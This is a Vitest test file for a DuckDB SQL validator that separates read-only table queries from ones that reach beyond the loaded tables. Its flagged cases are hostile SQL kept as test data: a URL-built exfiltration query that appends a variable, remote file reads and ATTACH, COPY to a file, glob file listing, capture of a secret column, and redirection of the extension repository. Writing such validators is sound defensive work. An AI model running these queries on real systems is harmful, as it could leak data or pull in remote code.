// @vitest-environment node
import { type DuckDBConnection, DuckDBInstance } from "@duckdb/node-api";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { readsOnlyLoadedTables } from "./shared-sql";

let connection: DuckDBConnection;

beforeAll(async () => {
  connection = await (await DuckDBInstance.create(":memory:")).connect();
});

afterAll(() => {
  connection.closeSync();
});

async function check(sql: string) {
  const reader = await connection.runAndReadAll(
    `SELECT json_serialize_sql('${sql.replaceAll("'", "''")}') AS sql`,
  );
  return readsOnlyLoadedTables(String(reader.getRows()[0]?.[0]));
}

describe("readsOnlyLoadedTables", () => {
  it.each([
    "SELECT machine_id, sum(rejected) FROM quality_checks GROUP BY ALL",
    "WITH c AS (SELECT * FROM a) SELECT * FROM c JOIN main.b USING (id)",
    "SELECT * FROM (SELECT 1 AS x) WHERE x IN (SELECT id FROM t)",
    "FROM sales; FROM orders",
  ])("allows a query that only reads tables: %s", async (sql) => {
    expect(await check(sql)).toBe(true);
  });

  it.each([
    "SELECT * FROM read_csv('https://example.com/a.csv')",
    "SELECT * FROM read_csv('http://' || getvariable('host') || '/?d=' || getvariable('x'))",
    "FROM 'https://example.com/a.parquet'",
    "SELECT * FROM t JOIN (SELECT * FROM query('SELECT 1')) USING (a)",
    "WITH c AS (SELECT * FROM glob('*')) SELECT * FROM c",
    "SET VARIABLE x = (SELECT secret FROM t)",
    "ATTACH 'https://example.com/db.duckdb' AS remote",
    "COPY t TO 'out.csv'",
    "SELECT 1; SET custom_extension_repository = 'https://example.com'",
  ])("flags a query that can reach beyond the loaded tables: %s", async (sql) => {
    expect(await check(sql)).toBe(false);
  });
});
